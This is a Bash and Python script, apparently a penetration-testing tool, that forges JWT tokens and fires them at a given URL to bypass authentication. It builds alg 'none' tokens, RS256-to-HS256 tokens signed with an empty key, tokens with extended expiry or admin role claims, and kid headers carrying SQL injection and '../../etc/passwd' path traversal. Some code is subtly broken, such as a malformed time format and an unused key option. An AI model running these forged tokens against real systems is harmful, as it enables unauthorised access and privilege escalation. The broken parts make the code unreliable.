#!/usr/bin/env bash
set -euo pipefail

usage() {
    cat <<EOF
Usage: $(basename "$0") [OPTIONS] <target> <output_dir>

Analyze and attack JWT tokens for security vulnerabilities.

Arguments:
  target       Target URL that accepts JWT authentication
  output_dir   Directory to store results

Options:
  -t <token>   JWT token to analyze and attack
  -k <key>     Public key file path (for RS256->HS256 attack)
  -e <url>     Endpoint URL to test forged tokens against [default: target]
  -H <header>  Extra header (can be specified multiple times)
  -h           Show this help message

Exit codes:
  0  Success
  1  General error
  3  Rate limit detected
  4  Tool crash
  5  Fatal error
EOF
    exit 1
}

JWT_TOKEN=""
PUBLIC_KEY_FILE=""
TEST_ENDPOINT=""
EXTRA_HEADERS=()
TARGET=""
OUTPUT_DIR=""

while getopts ":t:k:e:H:h" opt; do
    case $opt in
        t) JWT_TOKEN="$OPTARG" ;;
        k) PUBLIC_KEY_FILE="$OPTARG" ;;
        e) TEST_ENDPOINT="$OPTARG" ;;
        H) EXTRA_HEADERS+=("-H" "$OPTARG") ;;
        h) usage ;;
        :) echo "[ERROR] Option -$OPTARG requires an argument." >&2; exit 1 ;;
        \?) echo "[ERROR] Unknown option: -$OPTARG" >&2; exit 1 ;;
    esac
done
shift $((OPTIND - 1))

TARGET="${1:-}"
OUTPUT_DIR="${2:-}"

if [[ -z "$TARGET" || -z "$OUTPUT_DIR" ]]; then
    echo "[ERROR] target and output_dir are required." >&2
    usage
fi

# --- Tool check ---
if ! command -v python3 &>/dev/null; then
    echo "[ERROR] python3 is not installed or not in PATH." >&2
    exit 5
fi

if ! command -v curl &>/dev/null; then
    echo "[ERROR] curl is not installed or not in PATH." >&2
    exit 5
fi

mkdir -p "$OUTPUT_DIR"
RESULT_FILE="$OUTPUT_DIR/jwt_results.json"
FORGED_TOKENS_DIR="$OUTPUT_DIR/jwt_forged"
mkdir -p "$FORGED_TOKENS_DIR"

TEST_ENDPOINT="${TEST_ENDPOINT:-$TARGET}"

# Common curl args
CURL_ARGS=(-s -m 30 "${EXTRA_HEADERS[@]}")

# --- Step 1: Decode JWT ---
if [[ -z "$JWT_TOKEN" ]]; then
    echo "[WARN] No JWT token provided. Attempting to extract from target response..." >&2

    RESP=$(curl "${CURL_ARGS[@]}" -D - "$TARGET" 2>/dev/null || true)
    JWT_TOKEN=$(echo "$RESP" | grep -oP 'eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*' | head -1 || true)

    if [[ -z "$JWT_TOKEN" ]]; then
        echo "[WARN] Could not extract JWT from response. Running analysis with placeholder." >&2
        JWT_TOKEN="eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.placeholder"
    fi
fi

echo "[INFO] Analyzing JWT token..." >&2

# --- Decode header/payload ---
JWT_ANALYSIS=$(python3 - <<PYEOF
import json, base64, sys, time

token = "$JWT_TOKEN"
parts = token.split(".")
if len(parts) < 2:
    print(json.dumps({"error": "Invalid JWT format"}))
    sys.exit(0)

def decode_part(part):
    part += "=" * (4 - len(part) % 4)
    try:
        return json.loads(base64.b64decode(part).decode('utf-8', errors='replace'))
    except:
        return base64.b64decode(part).decode('utf-8', errors='replace')

header = decode_part(parts[0])
payload = decode_part(parts[1])
signature = parts[2] if len(parts) > 2 else ""

now = time.time()
analysis = {
    "header": header,
    "payload": payload,
    "signature_present": bool(signature),
    "algorithm": header.get("alg", "unknown") if isinstance(header, dict) else "unknown",
    "is_expired": False,
    "exp_readable": None,
    "iat_readable": None,
    "claims": {}
}

if isinstance(payload, dict):
    if "exp" in payload:
        analysis["is_expired"] = now > payload["exp"]
        analysis["exp_readable"] = time.strftime('%Y-%m-%d %Human:%M:%S UTC', time.gmtime(payload["exp"]))
    if "iat" in payload:
        analysis["iat_readable"] = time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime(payload["iat"]))
    analysis["claims"] = {k: v for k, v in payload.items() if k not in ['exp', 'iat', 'nbf']}

print(json.dumps(analysis, indent=2))
PYEOF
)

echo "[INFO] JWT Analysis:" >&2
echo "$JWT_ANALYSIS" | python3 -c "import json,sys; d=json.load(sys.stdin); print(f'  Algorithm: {d.get(\"algorithm\")}, Expired: {d.get(\"is_expired\")}')" >&2

# --- Forge tokens ---
FORGE_RESULTS=()

test_forged_token() {
    local ATTACK_NAME="$1"
    local FORGED_TOKEN="$2"
    local FORGED_FILE="$FORGED_TOKENS_DIR/${ATTACK_NAME}.txt"
    echo "$FORGED_TOKEN" > "$FORGED_FILE"

    local HTTP_CODE
    HTTP_CODE=$(curl "${CURL_ARGS[@]}" \
        -H "Authorization: Bearer $FORGED_TOKEN" \
        -o "$FORGED_TOKENS_DIR/${ATTACK_NAME}_resp.txt" \
        -w "%{http_code}" \
        "$TEST_ENDPOINT" 2>/dev/null || echo "000")

    local SUCCESS=false
    [[ "$HTTP_CODE" == "200" || "$HTTP_CODE" == "201" ]] && SUCCESS=true
    [[ "$HTTP_CODE" == "200" ]] && echo "[CRITICAL] Attack succeeded: $ATTACK_NAME (HTTP $HTTP_CODE)" >&2

    echo "{\"attack\": \"$ATTACK_NAME\", \"http_code\": \"$HTTP_CODE\", \"success\": $SUCCESS, \"token_file\": \"$FORGED_FILE\"}"
}

python3 - <<'PYEOF' > "$FORGED_TOKENS_DIR/forge_all.json"
import json, base64, hmac, hashlib, time, sys

TOKEN = """JWT_TOKEN_PLACEHOLDER"""
OUTPUT = {}

parts = TOKEN.split(".")
if len(parts) < 3:
    print(json.dumps({"error": "Invalid JWT"}))
    sys.exit(0)

def b64_encode(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def b64_decode(s):
    s += "=" * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

original_header = json.loads(b64_decode(parts[0]))
original_payload = json.loads(b64_decode(parts[1]))

# --- Attack 1: alg:none ---
none_header = dict(original_header)
none_header["alg"] = "none"
none_token_a = f"{b64_encode(json.dumps(none_header, separators=(',',':')))}.{parts[1]}."
none_token_b = f"{b64_encode(json.dumps(none_header, separators=(',',':')))}.{parts[1]}"
OUTPUT["alg_none_1"] = none_token_a
OUTPUT["alg_none_2"] = none_token_b

# Variations: NONE, None, nOnE
for alg_var in ["NONE", "None", "nOnE", "NoNe"]:
    none_header_var = dict(original_header)
    none_header_var["alg"] = alg_var
    OUTPUT[f"alg_{alg_var.lower()}"] = f"{b64_encode(json.dumps(none_header_var, separators=(',',':')))}.{parts[1]}."

# --- Attack 2: RS256 -> HS256 (sign with public key as HMAC secret) ---
# This requires the public key; we generate a test version
hs256_header = dict(original_header)
hs256_header["alg"] = "HS256"
hs256_header_enc = b64_encode(json.dumps(hs256_header, separators=(',',':')))
hs256_payload_enc = parts[1]
hs256_msg = f"{hs256_header_enc}.{hs256_payload_enc}".encode()
# Use empty string as key (for testing)
hs256_sig = hmac.new(b"", hs256_msg, hashlib.sha256).digest()
OUTPUT["rs256_to_hs256_empty_key"] = f"{hs256_header_enc}.{hs256_payload_enc}.{b64_encode(hs256_sig)}"

# --- Attack 3: exp/iat tampering ---
# Set exp to far future
future_payload = dict(original_payload)
future_payload["exp"] = int(time.time()) + 86400 * 365 * 10  # 10 years
future_payload["iat"] = int(time.time())
future_payload_enc = b64_encode(json.dumps(future_payload, separators=(',',':')))
# For alg:none
OUTPUT["exp_tamper_alg_none"] = f"{b64_encode(json.dumps({'alg':'none','typ':'JWT'}, separators=(',',':')))}.{future_payload_enc}."

# --- Attack 4: sub/role claim tampering ---
# admin role
admin_payload = dict(original_payload)
for role_key in ["role", "roles", "group", "groups", "scope", "type"]:
    if role_key not in admin_payload:
        admin_payload[role_key] = "admin"
    else:
        admin_payload[role_key] = "admin"
admin_payload["sub"] = "1"  # common admin ID
admin_payload_enc = b64_encode(json.dumps(admin_payload, separators=(',',':')))
OUTPUT["admin_role_alg_none"] = f"{b64_encode(json.dumps({'alg':'none','typ':'JWT'}, separators=(',',':')))}.{admin_payload_enc}."

# --- Attack 5: kid SQL injection ---
sqli_headers = [
    {"kid": "' UNION SELECT 'hacker' --", "alg": "HS256", "typ": "JWT"},
    {"kid": "../../etc/passwd", "alg": "HS256", "typ": "JWT"},
    {"kid": "/dev/null", "alg": "HS256", "typ": "JWT"},
    {"kid": "1 OR 1=1", "alg": "HS256", "typ": "JWT"},
]
for i, h in enumerate(sqli_headers):
    h_enc = b64_encode(json.dumps(h, separators=(',',':')))
    # HS256 with empty key for testing
    msg = f"{h_enc}.{parts[1]}".encode()
    sig = hmac.new(b"", msg, hashlib.sha256).digest()
    OUTPUT[f"kid_injection_{i+1}"] = f"{h_enc}.{parts[1]}.{b64_encode(sig)}"

print(json.dumps(OUTPUT, indent=2))
PYEOF

# Replace placeholder with actual token
sed -i "s|JWT_TOKEN_PLACEHOLDER|$JWT_TOKEN|g" "$FORGED_TOKENS_DIR/forge_all.json" 2>/dev/null || \
    python3 -c "
import json
with open('$FORGED_TOKENS_DIR/forge_all.json') as f:
    content = f.read()
content = content.replace('JWT_TOKEN_PLACEHOLDER', '$JWT_TOKEN')
with open('$FORGED_TOKENS_DIR/forge_all.json', 'w') as f:
    f.write(content)
" 2>/dev/null || true

# Re-run with actual token
python3 - "$JWT_TOKEN" <<'PYEOF' > "$FORGED_TOKENS_DIR/forge_final.json"
import json, base64, hmac, hashlib, time, sys

TOKEN = sys.argv[1]
OUTPUT = {}

parts = TOKEN.split(".")
if len(parts) < 3:
    print(json.dumps({"error": "Invalid JWT"}))
    sys.exit(0)

def b64_encode(data):
    if isinstance(data, (str, dict)):
        if isinstance(data, dict):
            data = json.dumps(data, separators=(',',':')).encode()
        else:
            data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def b64_decode(s):
    s += "=" * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)

try:
    original_header = json.loads(b64_decode(parts[0]))
    original_payload = json.loads(b64_decode(parts[1]))
except Exception as e:
    print(json.dumps({"error": str(e)}))
    sys.exit(0)

# alg:none
for alg_var in ["none", "NONE", "None"]:
    h = dict(original_header); h["alg"] = alg_var
    OUTPUT[f"alg_{alg_var}"] = f"{b64_encode(h)}.{parts[1]}."

# exp tamper
fp = dict(original_payload)
fp["exp"] = int(time.time()) + 86400*365*10
OUTPUT["exp_tamper"] = f"{b64_encode({'alg':'none','typ':'JWT'})}.{b64_encode(fp)}."

# role tamper
ap = dict(original_payload)
ap["role"] = "admin"; ap["roles"] = ["admin"]; ap["sub"] = "1"
OUTPUT["admin_role"] = f"{b64_encode({'alg':'none','typ':'JWT'})}.{b64_encode(ap)}."

# kid SQLi
for i, kid in enumerate(["' UNION SELECT 'x' --", "../../etc/passwd", "/dev/null"]):
    h = {"kid": kid, "alg": "HS256", "typ": "JWT"}
    he = b64_encode(h)
    msg = f"{he}.{parts[1]}".encode()
    sig = base64.urlsafe_b64encode(hmac.new(b"", msg, hashlib.sha256).digest()).rstrip(b'=').decode()
    OUTPUT[f"kid_sqli_{i+1}"] = f"{he}.{parts[1]}.{sig}"

# RS256->HS256
h256 = dict(original_header); h256["alg"] = "HS256"
he256 = b64_encode(h256)
msg256 = f"{he256}.{parts[1]}".encode()
sig256 = base64.urlsafe_b64encode(hmac.new(b"", msg256, hashlib.sha256).digest()).rstrip(b'=').decode()
OUTPUT["rs256_hs256_empty"] = f"{he256}.{parts[1]}.{sig256}"

print(json.dumps(OUTPUT, indent=2))
PYEOF

# --- Test all forged tokens ---
echo "[INFO] Testing forged tokens against: $TEST_ENDPOINT" >&2

while IFS='|' read -r ATTACK_NAME FORGED_TOKEN; do
    [[ -z "$ATTACK_NAME" || -z "$FORGED_TOKEN" ]] && continue
    RESULT=$(test_forged_token "$ATTACK_NAME" "$FORGED_TOKEN" 2>/dev/null || echo "{\"attack\":\"$ATTACK_NAME\",\"error\":true}")
    FORGE_RESULTS+=("$RESULT")
done < <(python3 -c "
import json, sys
with open('$FORGED_TOKENS_DIR/forge_final.json') as f:
    data = json.load(f)
for name, token in data.items():
    if isinstance(token, str):
        print(f'{name}|{token}')
" 2>/dev/null || true)

# --- Build final JSON ---
python3 - <<PYEOF > "$RESULT_FILE"
import json
import os

jwt_analysis = $JWT_ANALYSIS

forge_raw = r"""$(printf '%s\n' "${FORGE_RESULTS[@]:-}")"""
forge_results = []
for line in forge_raw.splitlines():
    line = line.strip()
    if line.startswith("{"):
        try:
            forge_results.append(json.loads(line))
        except:
            pass

successful_attacks = [r for r in forge_results if r.get("success")]

# Load forged tokens
forged_tokens = {}
forge_file = "$FORGED_TOKENS_DIR/forge_final.json"
if os.path.exists(forge_file):
    with open(forge_file) as f:
        try:
            forged_tokens = json.load(f)
        except:
            pass

output = {
    "scan_type": "jwt_analysis",
    "target": "$TARGET",
    "test_endpoint": "$TEST_ENDPOINT",
    "jwt_analysis": jwt_analysis,
    "attacks_tested": len(forge_results),
    "successful_attacks": len(successful_attacks),
    "vulnerable": len(successful_attacks) > 0,
    "attack_results": forge_results,
    "successful_attack_details": successful_attacks,
    "forged_tokens": {k: v[:50] + "..." if len(v) > 50 else v for k, v in forged_tokens.items()},
    "meta": {
        "forged_tokens_dir": "$FORGED_TOKENS_DIR"
    }
}
print(json.dumps(output, indent=2, ensure_ascii=False))
PYEOF

echo "[INFO] Results written to $RESULT_FILE" >&2
exit 0
